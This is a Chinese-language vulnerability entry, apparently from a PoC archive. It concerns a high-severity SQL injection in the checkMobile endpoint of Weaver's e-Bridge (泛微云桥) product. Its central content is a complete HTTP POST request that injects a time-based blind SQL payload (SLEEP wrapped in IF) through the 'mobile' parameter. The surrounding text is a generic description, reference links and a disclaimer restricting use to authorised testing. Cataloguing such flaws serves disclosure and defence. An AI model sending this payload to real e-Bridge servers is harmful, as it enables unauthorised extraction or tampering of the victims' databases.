---
title: 泛微云桥 checkmobile SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微云桥
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0f692ced-bdb3-40a4-9fd8-5cd191df396d
biupoc_url: https://poc.biu.life/ti/7Y9bohrUrygISv2T6dG-6nvLoo5MvaG_YHVatYhEe-3_ynGT8f_Us7A6wHjrzkX63vr2ddFrWBerG2QYE5oxs7ztlg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9FcheckMobile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_48539059/article/details/144603897
- https://www.secevery.com/toBugInfo?id=1868610744662933506
- https://cn-sec.com/archives/3526763.html
- https://blog.csdn.net/jjjj1029056414/article/details/134956568
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 泛微云桥 checkmobile SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7Y9bohrUrygISv2T6dG-6nvLoo5MvaG_YHVatYhEe-3_ynGT8f_Us7A6wHjrzkX63vr2ddFrWBerG2QYE5oxs7ztlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微云桥
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /taste/checkMobile?company=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(5-(IF(18015%3E3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX&openid=1&source=1&userName=1 HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.114 Safari/537.36
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

独立文件：[`pocs/2024/2024_泛微云桥-checkmobile-sql注入漏洞.http`](../../pocs/2024/2024_泛微云桥-checkmobile-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0f692ced-bdb3-40a4-9fd8-5cd191df396d
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9FcheckMobile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_48539059/article/details/144603897
- https://www.secevery.com/toBugInfo?id=1868610744662933506
- https://cn-sec.com/archives/3526763.html
- https://blog.csdn.net/jjjj1029056414/article/details/134956568
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
